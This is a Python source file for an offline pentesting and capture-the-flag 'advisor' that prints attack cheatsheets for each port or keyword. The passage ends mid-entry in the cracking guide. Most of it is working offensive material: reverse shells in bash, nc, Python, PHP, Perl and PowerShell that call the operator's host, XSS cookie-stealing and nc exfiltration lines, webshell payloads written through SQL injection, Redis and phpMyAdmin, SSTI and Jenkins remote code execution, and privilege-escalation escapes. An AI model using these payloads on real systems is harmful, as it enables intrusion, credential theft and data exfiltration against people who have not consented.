"""
advisor.py — the "ask the tool" advisor. A deterministic offline encyclopedia
that teaches you what to do. This REPLACES the (banned) AI: you type a topic, it
prints a full methodology/cheatsheet — no model, no guessing, no internet.

Usage:
    python3 run.py advise <keyword>
    e.g.  advise smb | advise 445 | advise lfi | advise ssti | advise ad | advise list
"""
from __future__ import annotations

from . import ui
from .playbook import BANNER_CVES

# keyword/alias -> canonical topic
ALIASES = {
    # --- services by port + name ---
    "21": "ftp", "ftp": "ftp",
    "22": "ssh", "ssh": "ssh",
    "23": "telnet", "telnet": "telnet",
    "25": "smtp", "smtp": "smtp", "465": "smtp", "587": "smtp",
    "53": "dns", "dns": "dns", "domain": "dns",
    "80": "web", "443": "web", "8080": "web", "8000": "web", "web": "web",
    "http": "web", "https": "web", "website": "web",
    "110": "pop3", "pop3": "pop3", "143": "imap", "imap": "imap",
    "111": "nfs", "2049": "nfs", "nfs": "nfs",
    "135": "rpc", "rpc": "rpc", "msrpc": "rpc",
    "139": "smb", "445": "smb", "smb": "smb", "samba": "smb", "netbios": "smb",
    "161": "snmp", "snmp": "snmp", "162": "snmp",
    "389": "ldap", "636": "ldap", "ldap": "ldap", "3268": "ldap",
    "1433": "mssql", "mssql": "mssql", "sqlserver": "mssql",
    "1521": "oracle", "oracle": "oracle", "tns": "oracle",
    "3306": "mysql", "mysql": "mysql", "mariadb": "mysql",
    "3389": "rdp", "rdp": "rdp",
    "5432": "postgres", "postgres": "postgres", "postgresql": "postgres",
    "5900": "vnc", "vnc": "vnc",
    "5985": "winrm", "5986": "winrm", "winrm": "winrm",
    "6379": "redis", "redis": "redis",
    "27017": "mongodb", "mongodb": "mongodb", "mongo": "mongodb",
    # --- web vulns ---
    "lfi": "lfi", "path_trav": "lfi", "inclusion": "lfi", "traversal": "lfi",
    "rfi": "rfi",
    "sqli": "sqli", "sql": "sqli", "injection": "sqli",
    "rce": "cmd", "cmd": "cmd", "command": "cmd", "cmd_inject": "cmd",
    "xss": "xss", "css": "xss",
    "ssti": "ssti", "template": "ssti",
    "xxe": "xxe", "xml": "xxe",
    "ssrf": "ssrf",
    "idor": "idor", "bola": "idor",
    "upload": "upload", "file-upload": "upload", "webshell": "upload",
    "jwt": "jwt", "token": "jwt",
    "deser": "deser", "deserialization": "deser", "pickle": "deser",
    "redirect": "openredirect", "openredirect": "openredirect",
    # --- apps / CMS ---
    "wordpress": "wordpress", "wp": "wordpress", "wpscan": "wordpress",
    "joomla": "joomla", "drupal": "drupal",
    "tomcat": "tomcat", "jenkins": "jenkins", "phpmyadmin": "phpmyadmin", "pma": "phpmyadmin",
    "git": "git", "gitdump": "git",
    # --- post-exploitation ---
    "shell": "revshell", "revshell": "revshell", "reverse": "revshell",
    "bind": "bindshell", "bindshell": "bindshell",
    "upgrade": "shellupgrade", "tty": "shellupgrade", "stabilise": "shellupgrade",
    "transfer": "transfer", "download": "transfer", "upload-file": "transfer", "wget": "transfer",
    "privesc": "privesc", "priv": "privesc", "root": "privesc", "linpeas": "privesc",
    "winpriv": "winpriv", "windows-privesc": "winpriv", "winpeas": "winpriv",
    "gtfobins": "gtfobins", "gtfo": "gtfobins", "suid": "gtfobins", "sudo": "gtfobins",
    "cron": "cron", "crontab": "cron",
    "cap": "capabilities", "capabilities": "capabilities", "getcap": "capabilities",
    "docker": "docker", "lxd": "docker", "container": "docker", "escape": "docker",
    "pivot": "pivot", "pivoting": "pivot", "tunnel": "pivot", "chisel": "pivot", "proxychains": "pivot",
    # --- windows / AD ---
    "ad": "ad", "activedirectory": "ad", "active-directory": "ad",
    "kerberos": "kerberos", "kerberoast": "kerberos", "asrep": "kerberos",
    "bloodhound": "bloodhound", "sharphound": "bloodhound",
    "mimikatz": "mimikatz", "lsass": "mimikatz",
    "impacket": "impacket", "psexec": "impacket", "secretsdump": "impacket",
    "pth": "pth", "pass-the-hash": "pth", "ntlm": "pth",
    # --- cracking / misc ---
    "crack": "cracking", "hashcat": "cracking", "john": "cracking", "rockyou": "cracking",
    "hashid": "hashid", "identify": "hashid",
    "stego": "stego", "steghide": "stego", "exif": "stego",
    "nmap": "nmap", "scan": "nmap",
    "wordlist": "wordlists", "wordlists": "wordlists", "seclists": "wordlists",
    "method": "methodology", "methodology": "methodology", "start": "methodology",
    "list": "list", "topics": "list", "help": "list",
}

GUIDES = {
    "methodology": """\
GENERAL METHODOLOGY (any target)
1. Recon:   reconx <ip> --auto --loot --steps   (or --pwn <YOUR_IP>)
2. Enumerate EVERY open port fully before exploiting — the way in is often the
   quietest service, not the obvious one.
3. Foothold: get a shell or file read via the weakest service.
4. Stabilise: upgrade to a real TTY (see `advise shellupgrade`).
5. Loot user flag (usually /home/<user>/user.txt).
6. Privesc: `advise privesc`. Loot root flag (/root/root.txt).
Golden rule: a password/username on one service often unlocks another
(FTP creds -> SSH, SMB creds -> login, DB creds -> web admin). Reuse EVERYTHING.""",

    "nmap": """\
NMAP CHEATSHEET
1. Fast all-ports:   nmap -p- --min-rate 5000 -T4 <ip> -oN ports.txt
2. Service+scripts:  nmap -sC -sV -p<ports> <ip> -oN services.txt
3. UDP top:          nmap -sU --top-ports 50 <ip>
4. Vuln scripts:     nmap --script vuln -p<ports> <ip>
5. Over VPN add:     -Pn (host blocks ping)  and lower -T to -T3
6. Specific:         nmap -p445 --script smb-vuln-* <ip>
reconx does the fast async equivalent + per-port advice for you.""",

    "ftp": """\
FTP (21)
1. Anonymous:  ftp <ip>   (user: anonymous, pass: anything)  — reconx --loot does this.
2. Version:    nmap -p21 -sV --script ftp-anon,ftp-vsftpd-backdoor,ftp-proftpd-backdoor <ip>
   - vsftpd 2.3.4 -> backdoor (CVE-2011-2523)   (reconx --exploit auto-fires this)
   - ProFTPd 1.3.5 -> mod_copy (SITE CPFR/CPTO) -> write a webshell
3. Download all:   wget -r ftp://anonymous:anon@<ip>/
4. Upload (if writable + web root):  put shell.php
5. Brute (last):   hydra -L users.txt -P rockyou.txt ftp://<ip>
6. Loot: read every file for creds/usernames -> reuse on SSH/SMB/web.""",

    "ssh": """\
SSH (22)
1. Version:  nmap -p22 -sV <ip>   (OpenSSH <7.7 -> user enumeration CVE-2018-15473)
2. Try creds you found elsewhere FIRST:  ssh user@<ip>
3. Private key found? chmod 600 key; ssh -i key user@<ip>
   - passphrase: ssh2john key > hash; john --wordlist=rockyou.txt hash
4. Host key / old ciphers:  ssh -oHostKeyAlgorithms=+ssh-rsa user@<ip>
5. Brute (slow, last resort): hydra -l <user> -P rockyou.txt ssh://<ip>
6. Note: SSH is rarely the way IN — it's where you USE creds found elsewhere.""",

    "telnet": """\
TELNET (23)
1. telnet <ip>   — try blank / default creds, read the banner for the device/OS.
2. Often on routers/IoT: admin/admin, root/root, default device passwords.
3. Capture banner: nc <ip> 23. Old devices -> search the banner for a CVE.""",

    "smtp": """\
SMTP (25/465/587)
1. Banner + verbs:  nc <ip> 25   then: EHLO x ; HELP ; VRFY root
2. User enum:  smtp-user-enum -M VRFY -U users.txt -t <ip>
3. nmap -p25 --script smtp-commands,smtp-enum-users,smtp-open-relay <ip>
4. Open relay -> send mail. Harvested usernames -> spray on SSH/SMB/web.""",

    "dns": """\
DNS (53)
1. Zone transfer:  dig axfr @<ip> <domain>     (big win if allowed)
2. Records:        dig any <domain> @<ip> ; host -t ns <domain> <ip>
3. Subdomains:     gobuster dns -d <domain> -r <ip> -w subdomains.txt
4. Add the domain to /etc/hosts so vhosts resolve to <ip>.""",

    "web": """\
WEB (80/443/8080)
1. Fingerprint:  whatweb http://<ip> ; curl -I http://<ip> ; browse + view-source.
2. Vhosts:  add '<ip> name' to /etc/hosts; gobuster vhost -u http://<ip> -w subdomains.txt
3. Dirs/files:  gobuster dir -u http://<ip> -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak,zip
   feroxbuster -u http://<ip> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt
4. Quick wins:  /robots.txt, /.git/ (`advise git`), /backup, default creds, admin panels.
5. CMS:  WordPress -> `advise wordpress`; Tomcat -> `advise tomcat`; also joomla/drupal.
6. Params (?id= ?file= ?page= ?q=): test sqli / lfi / cmd / ssti / xss (see each topic).
7. nmap --script http-enum,http-shellshock,http-git -p80 <ip>""",

    "lfi": """\
LFI / PATH TRAVERSAL  (?page= ?file= ?include=)
1. Confirm:  ?page=../../../../etc/passwd   (reconx detects this)
2. Filter bypass:
   - ....//....//etc/passwd        (strip-once)
   - ..%2f..%2fetc%2fpasswd        (URL-encode)
   - ../../etc/passwd%00           (null byte, old PHP)
3. Read source:  php://filter/convert.base64-encode/resource=index.php  (decode base64)
   reconx --exploit does this automatically.
4. Read flags:  ?page=../../../../home/<user>/user.txt
5. LFI -> RCE:
   - log poisoning: poison User-Agent with <?php system($_GET['c']); ?> then
     ?page=/var/log/apache2/access.log&c=id
   - ?page=php://input  with PHP in POST body
   - ?page=data://text/plain;base64,<b64 of php>
   - PHP session: write payload to a field, include /var/lib/php/sessions/sess_<id>""",

    "rfi": """\
REMOTE FILE INCLUSION  (allow_url_include=On, rare but instant RCE)
1. Host a shell:  echo '<?php system($_GET["c"]);?>' > s.txt ; python3 -m http.server 80
2. Include it:    ?page=http://<YOUR_IP>/s.txt&c=id
3. If extensions appended: add ? or %00 -> http://<YOUR_IP>/s.txt?""",

    "sqli": """\
SQL INJECTION  (?id= login forms)
1. Detect:   add '  -> SQL error = vulnerable. reconx detects this. Also try ' and 1=1-- -
2. Login bypass:  ' OR 1=1-- -   (as username; blank password)
3. Columns:  ?id=1 ORDER BY 3-- -   (increase until error)
4. UNION dump:
   ?id=0 UNION SELECT 1,2,3-- -                       (find reflected column)
   ?id=0 UNION SELECT 1,table_name,3 FROM information_schema.tables-- -
   ?id=0 UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
   ?id=0 UNION SELECT 1,concat(user,0x3a,pass),3 FROM users-- -
5. Read files (MySQL):  UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
6. Write webshell:  UNION SELECT 1,'<?php system($_GET[c]);?>',3 INTO OUTFILE '/var/www/html/s.php'-- -
7. Automate:  sqlmap -u 'http://<ip>/page?id=1' --batch --dbs  then --dump  (--os-shell for RCE)
8. Blind: sqlmap --technique=B (boolean) or T (time-based sleep).""",

    "cmd": """\
COMMAND INJECTION  (?host= ?ip= ?cmd=)
1. Detect:  127.0.0.1;id  |  127.0.0.1|id  |  127.0.0.1`id`  |  127.0.0.1$(id)  |  127.0.0.1%0aid
   reconx detects 'uid=' in the response (and --shell auto-fires a revshell).
2. Read flag:  127.0.0.1;cat /home/*/user.txt
3. Reverse shell:
   127.0.0.1;bash -c 'bash -i >& /dev/tcp/<YOUR_IP>/4444 0>&1'   (listener: nc -lvnp 4444)
4. Filter bypass:  ${IFS} for spaces, %0a newline, backticks, quotes b""a""sh,
   base64:  echo <b64>|base64 -d|bash""",

    "xss": """\
XSS (reflected / stored)
1. Confirm reflection:  <script>alert(1)</script>  or  "><img src=x onerror=alert(1)>
   reconx flags reflected markers. Try in every param + form field + headers.
2. Steal cookies:  <script>new Image().src='http://<YOU>/c='+document.cookie</script>
   (listen: python3 -m http.server 80 ; watch the request log for the cookie)
3. Filter bypass:  <sCrIpT>, <svg/onload=alert(1)>, event handlers, HTML entities.
4. Stored XSS in an admin-viewed field = steal an admin session. CTF flags are
   often in an admin cookie or on an admin-only page.""",

    "ssti": """\
SERVER-SIDE TEMPLATE INJECTION
1. Detect:  {{7*7}} -> 49  (Jinja2/Twig) ; ${7*7} -> 49 (Freemarker) ; #{7*7} (Ruby)
   reconx detects the {{7*7}} -> 49 case.
2. Jinja2 (Python/Flask) RCE:
   {{ ''.__class__.__mro__[1].__subclasses__() }}      (find Popen index)
   {{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
   {{ cycler.__init__.__globals__.os.popen('id').read() }}   (short, reliable)
3. Twig (PHP):  {{['id']|filter('system')}}
4. Freemarker:  <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
5. Then swap 'id' for a reverse shell command.""",

    "xxe": """\
XXE (XML External Entity)  — any endpoint that parses XML
1. Read a file:
   <?xml version="1.0"?>
   <!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
   <r>&x;</r>   (put &x; where the app echoes a value)
2. Blind / OOB:  host a DTD, use SYSTEM "http://<YOU>/evil.dtd" to exfil.
3. PHP wrapper read source:  file= php://filter/convert.base64-encode/resource=index.php
4. SSRF via XXE: SYSTEM "http://169.254.169.254/" (cloud metadata).""",

    "ssrf": """\
SSRF (server fetches a URL you control:  ?url= ?img= ?next=)
1. Confirm:  ?url=http://<YOUR_IP>/   (watch your http server for the hit)
2. Internal scan:  ?url=http://127.0.0.1:<port>/   (reach services bound to localhost)
3. Cloud metadata:  http://169.254.169.254/latest/meta-data/   (AWS creds!)
4. Bypass filters:  http://127.0.0.1 -> http://0177.0.0.1 , http://[::], http://localhost,
   a domain you own that resolves to 127.0.0.1, or '@' tricks: http://trusted@127.0.0.1
5. Wrappers:  file:///etc/passwd , gopher:// (craft raw TCP -> internal redis/db).""",

    "idor": """\
IDOR / BROKEN ACCESS CONTROL
1. Spot an id in URL/body/cookie:  /account?id=1004 , /invoice/55, user_id in JSON.
2. Change it:  id=1003, id=1, id=0, negative, or another user's id.
3. Try other verbs/endpoints:  GET -> POST/PUT/DELETE, /admin, /api/v1/users/<id>.
4. Guess sequential ids, UUIDs leaked elsewhere, or base64/encoded ids (decode, change, re-encode).""",

    "upload": """\
FILE UPLOAD -> WEBSHELL
1. Simplest:  upload shell.php = <?php system($_GET['c']); ?>  then browse it ?c=id
2. Extension bypass:  .phtml .php3 .php5 .pHp ; double .php.jpg ; trailing dot/space/%00.
3. Content-Type bypass:  set Content-Type: image/png in the request.
4. Magic bytes:  prepend GIF89a; to the file so it "looks" like an image.
5. .htaccess trick: upload .htaccess -> AddType application/x-httpd-php .jpg ; then shell.jpg.
6. Find where it lands:  /uploads/ /images/ — gobuster if unknown. Then revshell.""",

    "jwt": """\
JWT ATTACKS (header.payload.signature, base64url)
1. Decode:  echo <part> | base64 -d   (or jwt.io offline). Look at alg + claims.
2. alg=none:  set header {"alg":"none"}, drop the signature, edit claims (admin:true).
3. Weak secret (HS256):  hashcat -m 16500 token.txt rockyou.txt   -> re-sign with the key.
4. kid/jku/x5u injection, or RS256->HS256 confusion (sign with the public key as HMAC secret).
5. Tool:  python3 -c (jwt_tool) if available. Tamper claims -> privilege escalation.""",

    "deser": """\
INSECURE DESERIALIZATION
1. Python pickle:  any base64 blob fed to pickle.loads -> RCE.
   payload: class E: def __reduce__(self): return (os.system,("<cmd>",))
2. PHP:  unserialize() of user input -> gadget chains (phpggc tool).
3. Java:  ysoserial payloads (CommonsCollections) -> ObjectInputStream RCE.
4. Node:  node-serialize _$$ND_FUNC$$_ IIFE. Spot a serialized cookie/param, swap in a payload.""",

    "openredirect": """\
OPEN REDIRECT  (?next= ?url= ?return=)
1. ?next=https://evil.com -> if it redirects, confirmed.
2. Bypass:  //evil.com , https:evil.com , https://trusted.com@evil.com , /\\evil.com
3. Low severity alone; chains into SSRF, OAuth token theft, phishing.""",

    "wordpress": """\
WORDPRESS
1. Scan:  wpscan --url http://<ip> --enumerate u,vp,vt   (u=users, vp=vuln plugins)
2. Brute a user:  wpscan --url http://<ip> -U admin -P rockyou.txt
3. Admin -> RCE:  Appearance > Theme Editor -> edit 404.php to a PHP shell, then browse it.
4. Check:  /wp-config.php (DB creds via LFI), xmlrpc.php (brute amplify), vuln plugin CVEs.""",

    "joomla": """\
JOOMLA / DRUPAL
1. Joomla:  joomscan --url http://<ip> ; admin -> edit a template for RCE.
   version: /administrator/manifests/files/joom.xml
2. Drupal:  droopescan scan drupal -u http://<ip>
   Drupalgeddon2 (CVE-2018-7600) / Drupalgeddon3 -> RCE on old Drupal.""",

    "tomcat": """\
APACHE TOMCAT (8080/8009)
1. Manager:  /manager/html — try tomcat:tomcat, admin:admin, tomcat:s3cret (reconx checks defaults).
2. Deploy a shell:  msfvenom -p java/jsp_shell_reverse_tcp LHOST=<YOU> LPORT=4444 -f war > s.war
   upload via manager, then browse /s/ to trigger. (or curl --upload-file s.war ...)
3. AJP (8009):  Ghostcat (CVE-2020-1938) -> read /WEB-INF/web.xml, sometimes RCE.""",

    "jenkins": """\
JENKINS (8080)
1. Default/weak login or open signup. Then:  Manage Jenkins > Script Console.
2. Groovy RCE:  "cmd".execute().text   or a full reverse shell:
   r=Runtime.getRuntime();r.exec(["bash","-c","bash -i >& /dev/tcp/<YOU>/4444 0>&1"])
3. /script endpoint directly if authed. Build steps also run shell.""",

    "phpmyadmin": """\
PHPMYADMIN
1. Login: root with blank/weak pass (reconx sprays defaults).
2. SQL tab -> write a webshell (needs FILE priv + known web root):
   SELECT '<?php system($_GET[c]);?>' INTO OUTFILE '/var/www/html/s.php'
3. Old versions: LFI / RCE CVEs (e.g. CVE-2018-12613 LFI). Grab DB creds -> reuse.""",

    "git": """\
EXPOSED .git  (/.git/ reachable — reconx flags this)
1. Dump:  git-dumper http://<ip>/.git/ ./loot   (or wget -r the .git folder)
2. Inspect:  cd loot; git log --all; git show <commit>; git stash list
3. Gold: hardcoded creds, API keys, config files, old source with the vuln.""",

    "snmp": """\
SNMP (161/udp)
1. snmpwalk -v2c -c public <ip>              (default community 'public')
2. onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt <ip>
3. snmp-check <ip>   (clean dump: users, processes, software, network, listening ports)
4. Gold: usernames, processes with passwords in their arguments, installed software versions.""",

    "nfs": """\
NFS (111/2049)
1. showmount -e <ip>                 (list exported shares)   — reconx --auto does this
2. mkdir /tmp/nfs; mount -o nolock -t nfs <ip>:/<share> /tmp/nfs
3. root_squash OFF -> become any UID: create a user with that uid, or plant an SUID root binary:
   cp /bin/bash bash; chmod +s bash   (as root on your box in the share) -> run ./bash -p on target
4. Look for ssh keys, configs, flags in the mounted share.""",

    "rpc": """\
MSRPC / RPCBIND (135/111)
1. rpcclient -U "" -N <ip>   then:  enumdomusers ; querydispinfo ; getdompwinfo
2. rpcinfo -p <ip>   (which RPC services -> NFS, etc.)
3. Harvested users -> password spray on SMB/LDAP/WinRM.""",

    "smb": """\
SMB (139/445)
1. Enum:    enum4linux-ng -A <ip>     (users, shares, OS, domain)
            nxc smb <ip> -u '' -p '' --shares     (netexec/crackmapexec)
2. Shares:  smbclient -N -L //<ip>    (null session) ;  smbmap -H <ip>  (r/w perms)
3. Browse:  smbclient -N //<ip>/<share>   then: recurse ON; prompt OFF; mget *
4. Vulns:   nmap -p445 --script smb-vuln-* <ip>
   - MS17-010 EternalBlue, Samba usermap (CVE-2007-2447), SambaCry (CVE-2017-7494)
5. With creds:  smbclient //<ip>/<share> -U <user>%<pass> ; nxc smb <ip> -u u -p p
6. Exec (creds):  impacket-psexec / wmiexec / smbexec <user>:<pass>@<ip>  (`advise impacket`)
7. Loot: configs, backups, .txt -> creds. reconx --loot pulls text files for you.""",

    "ldap": """\
LDAP (389/636/3268)
1. Anonymous bind dump:
   ldapsearch -x -H ldap://<ip> -b "dc=domain,dc=local"
   ldapsearch -x -H ldap://<ip> -s base namingcontexts   (find the base DN first)
2. nxc ldap <ip> -u '' -p '' --users --groups
3. Look for userPassword, description fields (passwords hidden there), service accounts.
4. Ties into AD -> `advise ad`.""",

    "mssql": """\
MSSQL (1433)
1. impacket-mssqlclient <user>:<pass>@<ip> -windows-auth   (or sa:blank)
2. RCE:  EXEC xp_cmdshell 'whoami';  (enable first: sp_configure 'xp_cmdshell',1; RECONFIGURE)
3. Read file:  SELECT * FROM OPENROWSET(BULK '/etc/passwd', SINGLE_CLOB) x;
4. Steal hash:  xp_dirtree '\\\\<YOU>\\x'  while responder runs -> crack NTLMv2.""",

    "mysql": """\
MYSQL (3306)
1. mysql -h <ip> -u root            (blank/weak password; reconx checks empty pass)
2. nmap -p3306 --script mysql-empty-password,mysql-users,mysql-databases <ip>
3. Dump:  show databases; use <db>; select * from users;   (creds -> reuse everywhere)
4. Read file:  select load_file('/etc/passwd');
5. Webshell (FILE priv + web root):  select '<?php system($_GET[c]);?>' into outfile '/var/www/html/s.php';""",

    "postgres": """\
POSTGRESQL (5432)
1. psql -h <ip> -U postgres        (try postgres:postgres / blank)
2. RCE (COPY TO/FROM PROGRAM):
   CREATE TABLE t(x text); COPY t FROM PROGRAM 'id';  SELECT * FROM t;
3. Read file:  COPY t FROM '/etc/passwd'; SELECT * FROM t;""",

    "oracle": """\
ORACLE TNS (1521)
1. SID enum:  odat sidguesser -s <ip> ; nmap --script oracle-sid-brute -p1521 <ip>
2. Creds:  odat passwordguesser -s <ip> -d <SID>
3. ODAT utlfile/externaltable -> read/write files, dbmsscheduler -> RCE.""",

    "rdp": """\
RDP (3389)
1. Connect:  xfreerdp /u:<user> /p:<pass> /v:<ip> +clipboard /cert:ignore
2. Spray/brute:  nxc rdp <ip> -u users.txt -p pass.txt   (careful: lockouts)
3. Pass-the-hash:  xfreerdp /u:<user> /pth:<NTLMhash> /v:<ip>
4. BlueKeep (CVE-2019-0708) on very old Windows.""",

    "winrm": """\
WINRM (5985/5986)  — Windows remote shell with creds
1. Test:  nxc winrm <ip> -u <user> -p <pass>   (shows 'Pwn3d!' if admin)
2. Shell:  evil-winrm -i <ip> -u <user> -p <pass>
3. With hash:  evil-winrm -i <ip> -u <user> -H <NTLMhash>
4. Inside: `advise winpriv` for Windows privesc.""",

    "redis": """\
REDIS (6379)  — unauthenticated
1. redis-cli -h <ip>    then:  INFO ; CONFIG GET dir ; keys *   (reconx detects open redis)
2. Webshell:  CONFIG SET dir /var/www/html; CONFIG SET dbfilename s.php;
   SET x "<?php system($_GET['c']);?>"; SAVE
3. SSH key:  write your pubkey into /root/.ssh/authorized_keys (dir=/root/.ssh, dbfilename=authorized_keys).
4. Cron (Debian):  dir=/var/spool/cron/crontabs -> write a cron reverse shell.""",

    "mongodb": """\
MONGODB (27017)  — often no auth
1. mongosh --host <ip>   (or mongo <ip>:27017)   then:  show dbs; use <db>; show collections;
2. db.<col>.find()   -> dump users/creds/flags.
3. NoSQL injection in web logins:  username[$ne]=1&password[$ne]=1  (bypass auth).""",

    "vnc": """\
VNC (5900)
1. vncviewer <ip>:5900   (try no-auth or weak password)
2. Crack a captured VNC password:  vncpwd  or  john.
3. Full desktop access -> read screen, grab creds, open a terminal.""",

    "pop3": """\
POP3/IMAP (110/143)
1. nc <ip> 110   then:  USER <u> ; PASS <p> ; LIST ; RETR 1   (read mail for creds/flags)
2. IMAP:  nc <ip> 143 ; a LOGIN <u> <p> ; a LIST "" * ; a SELECT INBOX ; a FETCH 1 BODY[]
3. Creds found elsewhere often open the mailbox -> flags hide in emails.""",

    "revshell": """\
REVERSE SHELLS  (listener on YOUR box: nc -lvnp 4444)   reconx: payload all <YOU> 4444
bash:   bash -c 'bash -i >& /dev/tcp/<YOU>/4444 0>&1'
sh:     sh -i >& /dev/tcp/<YOU>/4444 0>&1
nc:     nc <YOU> 4444 -e /bin/bash      (no -e? rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <YOU> 4444>/tmp/f)
python: python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("<YOU>",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
php:    php -r '$s=fsockopen("<YOU>",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
perl:   perl -e 'use Socket;$i="<YOU>";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
powershell: powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('<YOU>',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}"
URL-encode for web RCE. Then: `advise shellupgrade`.""",

    "bindshell": """\
BIND SHELL (target listens, you connect)  — use when a reverse shell is blocked outbound
target:  nc -lvnp 4444 -e /bin/bash     (or mkfifo variant)
you:     nc <target_ip> 4444
Prefer reverse shells; bind only when egress is filtered but a port is reachable.""",

    "shellupgrade": """\
UPGRADE A DUMB SHELL TO A REAL TTY
1. python3 -c 'import pty;pty.spawn("/bin/bash")'   (or /usr/bin/script -qc /bin/bash /dev/null)
2. Ctrl+Z   (background it)
3. On YOUR box:  stty raw -echo; fg   then press Enter twice
4. export TERM=xterm ; stty rows 50 cols 200   (for clear/less/vim + correct size)
Now arrows, tab-complete, and Ctrl+C won't kill the shell.""",

    "transfer": """\
FILE TRANSFER (get tools onto the target / pull loot off)
Serve from YOUR box:  python3 -m http.server 80
On target (Linux):   wget http://<YOU>/linpeas.sh ;  curl http://<YOU>/f -o f
No wget/curl:         exec 3<>/dev/tcp/<YOU>/80; echo -e "GET /f HTTP/1.0\\n">&3; cat<&3
Windows:             certutil -urlcache -f http://<YOU>/f.exe f.exe
                     powershell iwr http://<YOU>/f.exe -o f.exe
Base64 by hand:      base64 -w0 file  -> paste  -> base64 -d > file
Exfil back:          nc <YOU> 4444 < loot.tar   (you: nc -lvnp 4444 > loot.tar)""",

    "gtfobins": """\
GTFOBins — abuse a SUID binary or a sudo-allowed binary for root
(keep an offline copy of gtfobins.github.io before the match — `reconx kb`)
Check first:  sudo -l   and   find / -perm -4000 2>/dev/null
Common escapes (run the SUID binary, or 'sudo <bin>'):
  find . -exec /bin/sh -p \\; -quit        # find
  vim -c ':!/bin/sh'                       # vim / less / more / man / view
  awk 'BEGIN{system("/bin/sh")}'           # awk / gawk
  python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'
  perl -e 'exec "/bin/sh";'
  env /bin/sh -p ; bash -p                 # env / bash SUID
  nmap --interactive  then  !sh            # old nmap
  tar -cf /dev/null x --checkpoint=1 --checkpoint-action=exec=/bin/sh
  cp --help via LD_PRELOAD if sudo keeps env
With sudo + LD_PRELOAD allowed: compile a .so that setuid(0) and system("/bin/sh").""",

    "cron": """\
CRON PRIVESC
1. cat /etc/crontab ; ls -la /etc/cron.d /etc/cron.* ; cat /var/spool/cron/*
2. A root cron runs a script YOU can write to -> put a reverse shell / chmod +s /bin/bash in it.
3. Wildcard injection (tar/rsync/chown in a cron):  create files named --checkpoint=1
   --checkpoint-action=exec=sh\\ x.sh in the cron's working dir.
4. Watch for cron activity:  pspy  (no root needed — keep an offline copy).""",

    "capabilities": """\
LINUX CAPABILITIES PRIVESC
1. getcap -r / 2>/dev/null
2. cap_setuid on python:  python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'
3. cap_setuid on perl:    perl -e 'use POSIX;setuid(0);exec "/bin/sh";'
4. cap_dac_read_search -> read any file (e.g. /etc/shadow, root flag).""",

    "docker": """\
CONTAINER / DOCKER / LXD ESCAPE
1. In 'docker' group:  docker run -v /:/mnt -it alpine chroot /mnt sh   -> host root.
2. LXD group:  import an alpine image, lxc init with security.privileged=true,
   lxc config device add c disk source=/ path=/mnt -> read host /root.
3. Privileged container / mounted docker.sock:  curl --unix-socket /var/run/docker.sock ...
4. Check:  id (groups), ls -la /.dockerenv, cat /proc/1/cgroup.""",

    "privesc": """\
LINUX PRIVESC (after a shell)
1. Auto-enum:  ./linpeas.sh   (keep a local copy — no internet in the match)
2. Manual quick checks:
   sudo -l                            (misconfigured sudo -> `advise gtfobins`)
   find / -perm -4000 2>/dev/null     (SUID -> `advise gtfobins`)
   getcap -r / 2>/dev/null            (`advise capabilities`)
   cat /etc/crontab; ls -la /etc/cron.*   (`advise cron`)
   id                                 (docker/lxd group -> `advise docker`)
   cat /etc/passwd; ls -la /home/*; cat ~/.bash_history; cat /etc/shadow 2>/dev/null
   netstat -tlnp / ss -tlnp           (internal services -> `advise pivot`)
3. Creds everywhere: configs, .env, DB, history, /var/www, mail.
4. Kernel exploit LAST:  uname -a -> searchsploit (keep offline). Risky; can crash the box.""",

    "winpriv": """\
WINDOWS PRIVESC (after a shell)
1. Auto-enum:  winPEAS.exe   (keep offline).  whoami /priv ; whoami /groups
2. Tokens:  SeImpersonate/SeAssignPrimaryToken -> PrintSpoofer / GodPotato / JuicyPotato -> SYSTEM.
3. Services:  unquoted service paths, weak service perms (accesschk), writable service binary.
4. AlwaysInstallElevated (HKLM+HKCU = 1) -> msi payload runs as SYSTEM.
5. Stored creds:  cmdkey /list ; reg query HKLM /f password /t REG_SZ /s ; C:\\unattend.xml, Groups.xml (GPP).
6. `advise mimikatz` for dumping hashes once you're admin.""",

    "pivot": """\
PIVOTING / TUNNELING (reach a second network through the first box)
1. SSH local fwd:   ssh -L 8080:127.0.0.1:80 user@<box>     (reach box's localhost:80)
2. SSH dynamic (SOCKS):  ssh -D 1080 user@<box> ; then proxychains <tool> <internal_ip>
   (/etc/proxychains.conf -> socks5 127.0.0.1 1080)
3. chisel:  you: ./chisel server -p 9000 --reverse ;
            target: ./chisel client <YOU>:9000 R:socks   -> SOCKS on your :1080
4. Scan the internal net through the tunnel:  proxychains nmap -sT -Pn <internal>.""",

    "cracking": """\
PASSWORD / HASH CRACKING
1. ID the hash:  `advise hashid`  (hash-identifier / hashid / name-that-hash).
2. John:  john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt ; john --show hash.txt
   with format:  john --format=raw-md5 ...   /  sha512crypt etc.
3. Hashcat (GPU):  hashcat -m <mode> hash.txt rockyou.txt   (-m 0 MD5, 1000 NTLM, 1800 sha512crypt,
